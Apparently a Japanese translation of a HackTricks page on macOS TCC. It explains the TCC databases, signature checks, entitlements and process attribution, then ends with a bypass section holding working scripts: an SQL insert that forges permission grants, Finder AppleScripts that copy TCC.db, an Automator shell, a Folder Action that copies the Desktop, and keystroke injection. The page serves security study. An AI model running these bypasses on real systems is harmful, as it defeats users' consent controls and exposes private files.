# macOS TCC

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>**基本情報**

**TCC (Transparency, Consent, and Control)** は、アプリケーションの権限を管理するセキュリティプロトコルです。主な役割は、**位置情報サービス、連絡先、写真、マイク、カメラ、アクセシビリティ、フルディスクアクセス** といった機密性の高い機能を保護することです。アプリがこれらの要素にアクセスする前にユーザーの明示的な同意を必須とすることで、TCC はプライバシーを強化し、ユーザーが自分のデータをより適切に管理できるようにします。

アプリケーションが保護対象の機能へのアクセスを要求すると、ユーザーは TCC に接することになります。ユーザーには、**アクセスを許可または拒否** できるプロンプトが表示されます。さらに TCC は、**ファイルをアプリケーションにドラッグ＆ドロップする** といったユーザーの直接的な操作にも対応し、特定のファイルへのアクセスを許可します。これにより、アプリケーションがアクセスできるのは、明示的に許可されたものだけになります。

![TCC プロンプトの例](https://rainforest.engineering/images/posts/macos-tcc/tcc-prompt.png?1620047855)

**TCC** は、`/System/Library/PrivateFrameworks/TCC.framework/Support/tccd` にある **daemon** によって処理され、`/System/Library/LaunchDaemons/com.apple.tccd.system.plist` で設定されます（mach サービス `com.apple.tccd.system` を登録します）。

ログインしているユーザーごとに動作する **ユーザーモードの tccd** は、`/System/Library/LaunchAgents/com.apple.tccd.plist` で定義されており、mach サービス `com.apple.tccd` と `com.apple.usernotifications.delegate.com.apple.tccd` を登録します。

以下では、システムとして動作する tccd と、ユーザーとして動作する tccd を確認できます。

```bash
ps -ef | grep tcc
    0   374     1   0 Thu07PM ??         2:01.66 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd system
  501 63079     1   0  6:59PM ??         0:01.95 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd
```

権限は親アプリケーションから **継承** され、**権限** は **Bundle ID** と **Developer ID** に基づいて **追跡** されます。

### <span class="translation-source-anchor" id="tcc-databases"></span>TCC データベース

許可と拒否の設定は、いくつかの TCC データベースに保存されます。

- **`/Library/Application Support/com.apple.TCC/TCC.db`** にあるシステム全体のデータベース。
  - このデータベースは **SIP によって保護** されているため、書き込むには SIP バイパスが必要です。
- ユーザーごとの設定を保存するユーザー TCC データベース **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**。
  - このデータベースは保護されており、Full Disk Access のような高い TCC 権限を持つプロセスしか書き込めません（ただし、SIP による保護はありません）。

> [!WARNING]
> 上記のデータベースは、**読み取りアクセスも TCC によって保護** されています。そのため、TCC 権限を持つプロセスからでなければ、通常のユーザー TCC データベースを **読み取ることはできません**。
>
> ただし、こうした高い権限（**FDA** や **`kTCCServiceEndpointSecurityClient`** など）を持つプロセスは、ユーザーの TCC データベースに書き込めることを覚えておいてください。

- **3 つ目** の TCC データベースは **`/var/db/locationd/clients.plist`** にあり、**位置情報サービスへのアクセス** を許可されたクライアントを示します。
- **`/Library/Application Support/com.apple.TCC/REG.db`** には、登録された TCC データベースのパスが記録されます。仕込まれたユーザーデータベースは、登録されていなければ拒否される場合があります。このパスを知っているだけでは、どちらのデータベースへのアクセス権も得られません。<sup>[[6]](#references)</sup>
- **`/Library/Application Support/com.apple.TCC/MDMOverrides.plist`** には、管理対象の Privacy Preferences Policy Control（PPPC）の決定が含まれます。アプリに管理対象の許可があるにもかかわらず、通常の `access` の行にその許可がない場合は、これを確認してください。<sup>[[7]](#references)</sup>
- SIP によって保護されたファイル **`/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist`**（ただし、誰でも読み取り可能）は、TCC の例外を必要とするアプリケーションの許可リストです。

> [!TIP]
> **iOS** の TCC データベースは **`/private/var/mobile/Library/TCC/TCC.db`** にあります。

> [!TIP]
> **通知センターの UI** は、**システム TCC データベースを変更** できます。
>
> ```bash
> codesign -dv --entitlements :- /System/Library/PrivateFrameworks/TCC.framework/> Support/tccd
> [..]
> com.apple.private.tcc.manager
> com.apple.rootless.storage.TCC
> ```
>
> ただし、ユーザーは **`tccutil`** コマンドラインユーティリティを使用して **ルールをリセット** できます。このユーティリティには、文書化されたクエリ操作はありません。<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="query-the-databases"></span>データベースにクエリを実行する

{{#tabs}}
{{#tab name="user DB"}}

```bash
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}

{{#tab name="system DB"}}

```bash
sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Get all FDA
sqlite> select service, client, auth_value, auth_reason from access where service = "kTCCServiceSystemPolicyAllFiles" and auth_value=2;

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}
{{#endtabs}}

> [!TIP]
> 両方のデータベースを確認すると、アプリに許可されている権限、拒否されている権限、まだ設定されていない権限（要求時に確認を求められます）を確認できます。

- **`service`** は、TCCの **権限** を表す文字列です
- **`client`** は、権限が設定されている **バンドルID** または **バイナリへのパス** です
- **`client_type`** は、バンドル識別子(0)か絶対パス(1)かを示します

<details>

<summary>絶対パスの場合の実行方法</summary>

次のようなplistを用意して、**`launctl load you_bin.plist`** を実行するだけです。

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <!-- Label for the job -->
    <key>Label</key>
    <string>com.example.yourbinary</string>

    <!-- The path to the executable -->
    <key>Program</key>
    <string>/path/to/binary</string>

    <!-- Arguments to pass to the executable (if any) -->
    <key>ProgramArguments</key>
    <array>
        <string>arg1</string>
        <string>arg2</string>
    </array>

    <!-- Run at load -->
    <key>RunAtLoad</key>
    <true/>

    <!-- Keep the job alive, restart if necessary -->
    <key>KeepAlive</key>
    <true/>

    <!-- Standard output and error paths (optional) -->
    <key>StandardOutPath</key>
    <string>/tmp/YourBinary.stdout</string>
    <key>StandardErrorPath</key>
    <string>/tmp/YourBinary.stderr</string>
</dict>
</plist>
```

</details>

- **`auth_value`** には、denied(0)、unknown(1)、allowed(2)、limited(3) のいずれかの値が入ります。
- **`auth_reason`** には、Error(1)、User Consent(2)、User Set(3)、System Set(4)、Service Policy(5)、MDM Policy(6)、Override Policy(7)、Missing usage string(8)、Prompt Timeout(9)、Preflight Unknown(10)、Entitled(11)、App Type Policy(12) のいずれかの値が入ります。
- **csreq** フィールドは、実行するバイナリを検証し、TCC 権限を付与する方法を示します。

```bash
# Query to get cserq in printable hex
select service, client, hex(csreq) from access where auth_value=2;

# To decode it (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
BLOB="FADE0C000000003000000001000000060000000200000012636F6D2E6170706C652E5465726D696E616C000000000003"
echo "$BLOB" | xxd -r -p > terminal-csreq.bin
csreq -r- -t < terminal-csreq.bin

# To create a new one (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
REQ_STR=$(codesign -d -r- /Applications/Utilities/Terminal.app/ 2>&1 | awk -F ' => ' '/designated/{print $2}')
echo "$REQ_STR" | csreq -r- -b /tmp/csreq.bin
REQ_HEX=$(xxd -p /tmp/csreq.bin  | tr -d '\n')
echo "X'$REQ_HEX'"
```

- テーブルの **その他のフィールド** について詳しくは、[**このブログ記事を参照してください**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive).<sup>[[1]](#references)</sup>

アプリに **すでに付与されている権限** も `System Preferences --> Security & Privacy --> Privacy --> Files and Folders` で確認できます。

> [!TIP]
> ユーザーは **`tccutil`** を使用してルールを **リセット** できますが、許可の付与状況を調べるにはデータベースを確認する必要があります。<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="reset-tcc-permissions"></span>TCC権限をリセットする

```bash
# You can reset all the permissions given to an application with
tccutil reset All app.some.id

# Reset the permissions granted to all apps
tccutil reset All
```

#### <span class="translation-source-anchor" id="identify-apple-events-sender-and-target-grants"></span>Apple Eventsの送信元と対象への許可を特定する

Automationの許可は、すべてのアプリを制御する権限ではなく、**送信元から対象への**許可を判断するものです。ユーザーデータベースにアクセスできる場合は、[Apple Events](macos-apple-events.md) または以下のFinderワークフローを試す前に、許可された送信元と対象のペアを列挙してください。`csreq` は送信元を、`indirect_object_code_identity` は対象を識別します。nullでないblobは、上記の `csreq` の方法でデコードしてください。<sup>[[1]](#references)</sup>

```bash
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT client, indirect_object_identifier AS target, \
          hex(csreq) AS sender_req, \
          hex(indirect_object_code_identity) AS target_req \
   FROM access WHERE service='kTCCServiceAppleEvents' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="tcc-signature-checks"></span>TCC の署名チェック

TCC の **データベース** にはアプリケーションの **Bundle ID** が保存されますが、権限の使用を要求している App が正しいものかどうかを **確認する** ために、**署名** に関する **情報** も **保存されます**。

```bash
# From sqlite
sqlite> select service, client, hex(csreq) from access where auth_value=2;
#Get csreq

# From bash
echo FADE0C00000000CC000000010000000600000007000000060000000F0000000E000000000000000A2A864886F763640601090000000000000000000600000006000000060000000F0000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A364E33385657533542580000000000020000001572752E6B656570636F6465722E54656C656772616D000000 | xxd -r -p - > /tmp/telegram_csreq.bin
## Get signature checks
csreq -t -r /tmp/telegram_csreq.bin
(anchor apple generic and certificate leaf[field.1.2.840.113635.100.6.1.9] /* exists */ or anchor apple generic and certificate 1[field.1.2.840.113635.100.6.2.6] /* exists */ and certificate leaf[field.1.2.840.113635.100.6.1.13] /* exists */ and certificate leaf[subject.OU] = "6N38VWS5BX") and identifier "ru.keepcoder.Telegram"
```

> [!WARNING]
> したがって、同じ名前とバンドル ID を使用する別のアプリケーションは、ほかのアプリに付与された権限にアクセスできません。

### <span class="translation-source-anchor" id="entitlements--tcc-permissions"></span>Entitlements と TCC 権限

TCC の許可は **App Sandbox** の制限を上書きしません。サンドボックス化されたカメラクライアントには `com.apple.security.device.camera` が必要です。Apple は Hardened Runtime アプリ向けにもこの機能を提供しています。どちらの entitlement も、別途必要なユーザーの同意を求めるプロンプトを回避しません。サンドボックスの entitlement を、サンドボックス化されていないすべてのプロセスに無条件で必要なものとして扱わないでください。リクエストが失敗した場合は、実行ファイルの entitlements と、そのリクエストを担うアプリの両方を確認してください。<sup>[[8]](#references)[[9]](#references)</sup>

entitlements は plist ファイルであり、コード署名の一部です。また、コード署名内では special slots によってハッシュ化されます。entitlements は、カーネルコードによってカーネル内で照会される場合も、`csops(#169)` または `csops_audittoken(#170)` を使用するユーザーモードのコードによって照会される場合もあります。

ただし、アプリが `~/Desktop`、`~/Downloads`、`~/Documents` などの **特定のユーザーフォルダー** に **アクセスする** 場合、特定の権限を **持つ必要はなく**、**エンタイトルメントも必要ありません。** システムがアクセスを透過的に処理し、必要に応じて **ユーザーに確認を求めます**。

- [https://newosxbook.com/ent.php](https://newosxbook.com/ent.php)

Apple のアプリは **プロンプトを表示しません**。これらのアプリには、**entitlements** の一覧に **事前に付与された権限** が含まれています。つまり、**ポップアップが表示されることはなく**、**また**、どの **TCC データベースにも表示されません。** たとえば、次のとおりです。

```bash
codesign -dv --entitlements :- /System/Applications/Calendar.app
[...]
<key>com.apple.private.tcc.allow</key>
<array>
    <string>kTCCServiceReminders</string>
    <string>kTCCServiceCalendar</string>
    <string>kTCCServiceAddressBook</string>
</array>
```

これにより、Calendar がユーザーにリマインダー、カレンダー、アドレスブックへのアクセスを求めるのを回避できます。

> [!TIP]
> entitlement に関する公式ドキュメントに加えて、非公式の **entitlement に関する興味深い情報も** [**https://newosxbook.com/ent.jl**](https://newosxbook.com/ent.jl) で見つけることができます。

TCC の権限には、kTCCServiceAppleEvents、kTCCServiceCalendar、kTCCServicePhotos などがあります。すべてを定義した公開リストはありませんが、この [**既知の権限のリスト**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive#service) を確認できます。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="sensitive-unprotected-places"></span>保護されていない機密性の高い場所

- $HOME（そのもの）
- $HOME/.ssh、$HOME/.aws など
- /tmp

### <span class="translation-source-anchor" id="user-intent--comapplemacl"></span>ユーザーの意図 / com.apple.macl

前述のとおり、**ファイルをアプリにドラッグ\&ドロップすることで、そのアプリにファイルへのアクセスを許可できます**。このアクセスは TCC データベースには記録されず、ファイルの **拡張** **属性として** 記録されます。この属性には、許可されたアプリの **UUID が保存されます**：<sup>[[2]](#references)</sup>

```bash
xattr Desktop/private.txt
com.apple.macl

# Check extra access to the file
## Script from https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command
macl_read Desktop/private.txt
Filename,Header,App UUID
"Desktop/private.txt",0300,769FD8F1-90E0-3206-808C-A8947BEBD6C3

# Get the UUID of the app
otool -l /System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal| grep uuid
    uuid 769FD8F1-90E0-3206-808C-A8947BEBD6C3
```

> [!TIP]
> **`com.apple.macl`** 属性が tccd ではなく **Sandbox** によって管理されているのは興味深い点です。
>
> また、コンピューター上のアプリの UUID を許可するファイルを別のコンピューターに移しても、同じアプリでも UID が異なるため、そのアプリへのアクセスは許可されません。

拡張属性 `com.apple.macl` は **SIP によって保護されている** ため、ほかの拡張属性のように **消去できません**。ただし、[**この投稿で説明されているように**](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)、ファイルを **zip 圧縮** し、**削除** してから **展開** することで、この保護を無効にできます。<sup>[[3]](#references)</sup>






## <span class="translation-source-anchor" id="xnu-responsible-process-mechanism"></span>XNU の責任プロセスメカニズム

macOS/iOS では、**責任プロセス** メカニズムは、**TCC (Transparency, Consent, and Control)** フレームワークやその他のセキュリティシステムが使用する重要なセキュリティ機能です。子プロセスが連なる場合でも、ある操作の最終的な責任を負うプロセスを追跡します。

TCC が権限（カメラ、マイク、位置情報など）を確認するとき、必ずしもリクエストを直接行ったプロセスを確認するわけではありません。代わりに **責任プロセス** を確認します。通常、これは実際のリクエストがヘルパープロセスやデーモンから送信された場合でも、その操作を開始した GUI アプリケーションです。

リクエストが実際にどのアプリに帰属するかを特定するには、保護対象の操作を実行しながら TCC の `AttributionChain` メッセージをストリーミングします。API 呼び出しを行ったという理由だけでヘルパー実行ファイルに許可を割り当てるよりも、この方法のほうが信頼できます。報告された識別情報を、該当する `access` 行のバンドル ID またはパス、および署名要件と比較してください。<sup>[[10]](#references)</sup>

```bash
log stream --debug --predicate 'subsystem == "com.apple.TCC" AND eventMessage BEGINSWITH "AttributionChain"'
```

<details>
<summary>Responsible Process の設定方法</summary>

### <span class="translation-source-anchor" id="process-structure-fields"></span>プロセス構造体のフィールド

XNU の各プロセスには、2 つの重要な UUID 識別子が保持されています。

```c
// From bsd/sys/proc_internal.h
struct proc {
    // ...
    pid_t   p_responsible_pid;          // PID of the responsible process
    uint8_t p_uuid[16];                 // UUID from LC_UUID load command (self)
    uint8_t p_responsible_uuid[16];     // UUID of pid responsible for this process
    // ...
};
```

- **`p_uuid`**: プロセス自身のUUID（そのMach-Oバイナリの`LC_UUID`ロードコマンドから取得）
- **`p_responsible_pid`**: 責任プロセスのPID
- **`p_responsible_uuid`**: 責任プロセスのUUID（そのプロセスが終了した後も保持される）

### <span class="translation-source-anchor" id="how-responsible-process-is-set"></span>責任プロセスの設定方法

1. **プロセス作成時（Fork）**

`fork()`または`posix_spawn()`を介して新しいプロセスが作成されると、責任プロセスは親プロセスから継承されます（`exec()`システムコールは既存の`proc`構造体を再利用するため、ここではこの手順は繰り返されません）。

**場所**: `bsd/kern/kern_fork.c:1053`

```c
// In fork1_internal() - called during all process creation
proc_set_responsible_pid(child_proc, parent_proc->p_responsible_pid);
```

**重要なポイント:**
- 子プロセスは、親プロセスの `p_responsible_pid` を **継承** します
- これにより、プロセス階層を通じた **責任の連鎖** が生まれます
- 責任を負うプロセスは通常、元のGUIアプリケーションを指します

2. **中核となる関数: `proc_set_responsible_pid()`**

**場所**: `bsd/kern/kern_proc.c:4817-4831`

```c
void
proc_set_responsible_pid(proc_t target_proc, pid_t responsible_pid)
{
    target_proc->p_responsible_pid = responsible_pid;
    
    if (responsible_pid >= 0) {
        proc_t responsible_proc = proc_find(responsible_pid);
        if (responsible_proc != PROC_NULL) {
            // Copy the responsible process's UUID for persistent identification
            proc_getexecutableuuid(responsible_proc, 
                target_proc->p_responsible_uuid, 
                sizeof(target_proc->p_responsible_uuid));
            proc_rele(responsible_proc);
        }
    }
    return;
}
```

**この関数が行うこと:**
1. 対象プロセスに**責任元のPIDを設定する**
2. `proc_find()` を使用して**責任元プロセスを検索する**（参照カウントを増やす）
3. 責任元プロセスの `p_uuid` から対象プロセスの `p_responsible_uuid` に**UUIDをコピーする**
4. `proc_rele()` で**参照を解放する**（参照カウントを減らす）

3. **なぜPIDとUUIDの両方を保存するのか？**

両方を保存する方法は、重大な問題を解決します。

| フィールド | 目的 | 問題 | 解決策 |
|-------|---------|---------|----------|
| `p_responsible_pid` | 現在のプロセスを素早く検索する | プロセス終了後にPIDが再利用される可能性がある | 実行中のプロセスの検索に使用する |
| `p_responsible_uuid` | 永続的な識別 | プロセス終了後も保持される | セキュリティチェックと監査に使用する |

**問題**: 責任元プロセスが子プロセスより先に終了すると、そのPIDが再利用され、まったく別のプロセスに割り当てられる可能性があります。

**解決策**: UUIDは変更不可能で、責任元プロセスが終了した後も、そのプロセスに対応する特定のバイナリを一意に識別します。

### <span class="translation-source-anchor" id="process-creation-flow"></span>プロセス作成の流れ

```
┌─────────────────────────────────────────────────────────────┐
│ Parent Process (e.g., Safari)                               │
│ p_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81              │
│ p_responsible_pid: 1234 (points to itself)                 │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
└─────────────────────┬───────────────────────────────────────┘
                      │
                      │ fork() / posix_spawn()
                      ▼
         ┌────────────────────────────┐
         │ kern_fork.c:fork1_internal │
         │                            │
         │ proc_set_responsible_pid(  │
         │   child_proc,              │
         │   parent->p_responsible_pid│
         │ );                         │
         └────────────┬───────────────┘
                      │
                      ▼
         ┌────────────────────────────┐
         │ proc_set_responsible_pid() │
         │                            │
         │ 1. Set p_responsible_pid   │
         │ 2. Find responsible proc   │
         │ 3. Copy UUID               │
         │ 4. Release reference       │
         └────────────┬───────────────┘
                      │
                      ▼
┌─────────────────────────────────────────────────────────────┐
│ Child Process (e.g., SafariHelper)                          │
│ p_uuid: B266C9DD-8E3F-4AAA-9F1E-71D2E3CDEF82              │
│ p_responsible_pid: 1234 (inherited from parent)            │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
│                     (copied from Safari)                    │
└─────────────────────────────────────────────────────────────┘
```

### <span class="translation-source-anchor" id="uuid-source-lc_uuid-load-command"></span>UUID の取得元: LC_UUID ロードコマンド

`p_uuid` に保存されている UUID は、 **Mach-O 実行ファイルの `LC_UUID` ロードコマンド** に由来します:

1. **コンパイル時**

```bash
# When linking, the linker (ld) generates a unique UUID
$ ld -o myapp myapp.o
# Embedded in the Mach-O binary as LC_UUID load command
```

2. **実行時間**

**場所**: `bsd/kern/mach_loader.c:2393-2413`

```c
static load_return_t
load_uuid(struct uuid_command *uulp, char *command_end, load_result_t *result)
{
    if ((uulp->cmdsize < sizeof(struct uuid_command)) ||
        (((char *)uulp + sizeof(struct uuid_command)) > command_end)) {
        return LOAD_BADMACHO;
    }

    // Extract UUID from LC_UUID load command
    memcpy(&result->uuid[0], &uulp->uuid[0], sizeof(result->uuid));
    return LOAD_SUCCESS;
}
```

3. **プロセス構造に保存**

**場所**: `bsd/kern/kern_exec.c:2281`

```c
// After loading the Mach-O binary during exec()
proc_setexecutableuuid(p, &load_result.uuid[0]);
```

**場所**: `bsd/kern/kern_proc.c:1912-1915`

```c
void
proc_setexecutableuuid(proc_t p, const unsigned char *uuid)
{
    memcpy(p->p_uuid, uuid, sizeof(p->p_uuid));
}
```
</details>


## <span class="translation-source-anchor" id="tcc-privesc--bypasses"></span>TCC の権限昇格とバイパス

### <span class="translation-source-anchor" id="insert-into-tcc"></span>TCC への挿入

いずれかの時点で TCC データベースへの書き込みアクセスを得られた場合は、次のような方法でエントリを追加できます（コメントは削除してください）。

<details>

<summary>TCC への挿入例</summary>

```sql
INSERT INTO access (
    service,
    client,
    client_type,
    auth_value,
    auth_reason,
    auth_version,
    csreq,
    policy_id,
    indirect_object_identifier_type,
    indirect_object_identifier,
    indirect_object_code_identity,
    flags,
    last_modified,
    pid,
    pid_version,
    boot_uuid,
    last_reminded
) VALUES (
    'kTCCServiceSystemPolicyDesktopFolder', -- service
    'com.googlecode.iterm2', -- client
    0, -- client_type (0 - bundle id)
    2, -- auth_value  (2 - allowed)
    3, -- auth_reason (3 - "User Set")
    1, -- auth_version (always 1)
    X'FADE0C00000000C40000000100000006000000060000000F0000000200000015636F6D2E676F6F676C65636F64652E697465726D32000000000000070000000E000000000000000A2A864886F7636406010900000000000000000006000000060000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A483756375859565137440000', -- csreq is a BLOB, set to NULL for now
    NULL, -- policy_id
    NULL, -- indirect_object_identifier_type
    'UNUSED', -- indirect_object_identifier - default value
    NULL, -- indirect_object_code_identity
    0, -- flags
    strftime('%s', 'now'), -- last_modified with default current timestamp
    NULL, -- assuming pid is an integer and optional
    NULL, -- assuming pid_version is an integer and optional
    'UNUSED', -- default value for boot_uuid
    strftime('%s', 'now') -- last_reminded with default current timestamp
);
```

</details>

### <span class="translation-source-anchor" id="tcc-payloads"></span>TCCペイロード

TCC権限を持つアプリ内に入り込めた場合は、それらを悪用するためのTCCペイロードを掲載した次のページを確認してください。


{{#ref}}
macos-tcc-payloads.md
{{#endref}}

### Apple Events

Apple Eventsについては、次を参照してください。


{{#ref}}
macos-apple-events.md
{{#endref}}

### <span class="translation-source-anchor" id="automation-finder-to-fda"></span>Automation（Finder）からFDAへ\*

Automation権限のTCC名は **`kTCCServiceAppleEvents`** です。\
このTCC権限では、TCCデータベース内で **管理できるアプリケーション** も指定されます（つまり、この権限があってもすべてを管理できるわけではありません）。

**Finder** は、UIに表示されていなくても **常にFDAを持つ** アプリケーションです。そのため、Finderに対する **Automation** 権限があれば、その権限を悪用してFinderに **何らかの操作を実行させる** ことができます。\
この場合、あなたのアプリには **`kTCCServiceAppleEvents`** に対する **`com.apple.Finder`** 権限が必要です。<sup>[[4]](#references)</sup>

{{#tabs}}
{{#tab name="Steal users TCC.db"}}

```applescript
# This AppleScript will copy the system TCC database into /tmp
osascript<<EOD
tell application "Finder"
    set homeFolder to path to home folder as string
    set sourceFile to (homeFolder & "Library:Application Support:com.apple.TCC:TCC.db") as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}

{{#tab name="Steal systems TCC.db"}}

```applescript
osascript<<EOD
tell application "Finder"
    set sourceFile to POSIX file "/Library/Application Support/com.apple.TCC/TCC.db" as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}
{{#endtabs}}

報告されている書き込み手法の一つは、Finder への Automation 経路が利用できる場合に、Finder に**ユーザーの `com.apple.TCC` ディレクトリの名前を変更**させるものです。名前を変更したパスにあるデータベースをステージングディレクトリにコピーし、そこで変更を加えてから元の場所にコピーし、ディレクトリ名を戻します。新しい `kTCCServiceAppleEvents` 行には、送信元バイナリと Finder の**両方**を、それぞれのコード要件を含めて指定する必要があります。送信先の識別情報を指定せずに送信元だけに許可を与えても、同じことにはなりません。この手法はパスに依存するため、Finder の Automation 権限だけでデータベースに任意の書き込みができると決めつけず、対象の macOS リリースで検証してください。<sup>[[11]](#references)</sup>

> [!WARNING]
> この権限があれば、**Finder に TCC で制限されたフォルダへのアクセスを依頼**してファイルを受け取ることはできますが、私の知る限り、Finder の FDA アクセスを全面的に悪用するために**Finder に任意のコードを実行させることはできません**。
>
> したがって、FDA の機能をすべて悪用することはできません。

これは、Finder に対する Automation 権限を取得する際の TCC プロンプトです。

<figure><img src="../../../../images/image (27).png" alt="" width="244"><figcaption></figcaption></figure>

> [!CAUTION]
> **Automator** アプリには TCC 権限 **`kTCCServiceAppleEvents`** があるため、Finder などの**任意のアプリを制御できます**。したがって、Automator を制御する権限があれば、以下のようなコードで **Finder** も制御できます。

<details>

<summary>Automator 内でシェルを取得する</summary>

```applescript
osascript<<EOD
set theScript to "touch /tmp/something"

tell application "Automator"
   set actionID to Automator action id "com.apple.RunShellScript"
   tell (make new workflow)
      add actionID to it
      tell last Automator action
         set value of setting "inputMethod" to 1
         set value of setting "COMMAND_STRING" to theScript
      end tell
      execute it
   end tell
   activate
end tell
EOD
# Once inside the shell you can use the previous code to make Finder copy the TCC databases for example and not TCC prompt will appear
```

</details>

**Script Editor app,** でも同じことが起こります。Finder を制御できますが、AppleScript を使ってスクリプトを強制的に実行させることはできません。

### <span class="translation-source-anchor" id="automation-se-to-some-tcc"></span>Automation (SE) から一部の TCC へ

**System Events は Folder Actions を作成でき、Folder Actions は TCC で保護された一部のフォルダ**（Desktop、Documents、Downloads）にアクセスできるため、次のようなスクリプトを使ってこの動作を悪用できます。

```bash
# Create script to execute with the action
cat > "/tmp/script.js" <<EOD
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("cp -r $HOME/Desktop /tmp/desktop");
EOD

osacompile -l JavaScript -o "$HOME/Library/Scripts/Folder Action Scripts/script.scpt" "/tmp/script.js"

# Create folder action with System Events in "$HOME/Desktop"
osascript <<EOD
tell application "System Events"
    -- Ensure Folder Actions are enabled
    set folder actions enabled to true

    -- Define the path to the folder and the script
    set homeFolder to path to home folder as text
    set folderPath to homeFolder & "Desktop"
    set scriptPath to homeFolder & "Library:Scripts:Folder Action Scripts:script.scpt"

    -- Create or get the Folder Action for the Desktop
    if not (exists folder action folderPath) then
        make new folder action at end of folder actions with properties {name:folderPath, path:folderPath}
    end if
    set myFolderAction to folder action folderPath

    -- Attach the script to the Folder Action
    if not (exists script scriptPath of myFolderAction) then
        make new script at end of scripts of myFolderAction with properties {name:scriptPath, path:scriptPath}
    end if

    -- Enable the Folder Action and the script
    enable myFolderAction
end tell
EOD

# File operations in the folder should trigger the Folder Action
touch "$HOME/Desktop/file"
rm "$HOME/Desktop/file"
```

### <span class="translation-source-anchor" id="automation-se--accessibility-to-fda"></span>FDA に対する Automation (SE) + Accessibility

**`System Events`** に対する Automation と、Accessibility（`kTCCServicePostEvent` および `kTCCServiceAccessibility` を使用）を組み合わせると、**プロセスにキーストロークを送信**できます。これにより、Finder を悪用してユーザーの TCC.db を変更したり、任意のアプリに FDA を付与したりできます（ただし、この操作ではパスワードの入力を求められる場合があります）。

Finder を使用してユーザーの TCC.db を上書きする例:

```applescript
-- store the TCC.db file to copy in /tmp
osascript <<EOF
tell application "System Events"
    -- Open Finder
    tell application "Finder" to activate

    -- Open the /tmp directory
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke "/tmp"
    delay 1
    keystroke return
    delay 1

    -- Select and copy the file
    keystroke "TCC.db"
    delay 1
    keystroke "c" using {command down}
    delay 1

    -- Resolve $HOME environment variable
    set homePath to system attribute "HOME"

    -- Navigate to the Desktop directory under $HOME
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke homePath & "/Library/Application Support/com.apple.TCC"
    delay 1
    keystroke return
    delay 1

    -- Check if the file exists in the destination and delete if it does (need to send keystorke code: https://macbiblioblog.blogspot.com/2014/12/key-codes-for-function-and-special-keys.html)
    keystroke "TCC.db"
    delay 1
    keystroke return
    delay 1
    key code 51 using {command down}
    delay 1

    -- Paste the file
    keystroke "v" using {command down}
end tell
EOF
```

### <span class="translation-source-anchor" id="ktccserviceaccessibility-to-fda"></span>`kTCCServiceAccessibility` から FDA\* へ

[**Accessibility 権限を悪用するペイロード**](macos-tcc-payloads.md#accessibility)については、このページを確認してください。たとえば、FDA\* への権限昇格やキーロガーの実行に利用できます。

### <span class="translation-source-anchor" id="endpoint-security-client-to-fda"></span>**Endpoint Security Client から FDA へ**

**`kTCCServiceEndpointSecurityClient`** があれば、FDA を持っています。以上です。

### <span class="translation-source-anchor" id="system-policy-sysadmin-file-to-fda"></span>System Policy SysAdmin File から FDA へ

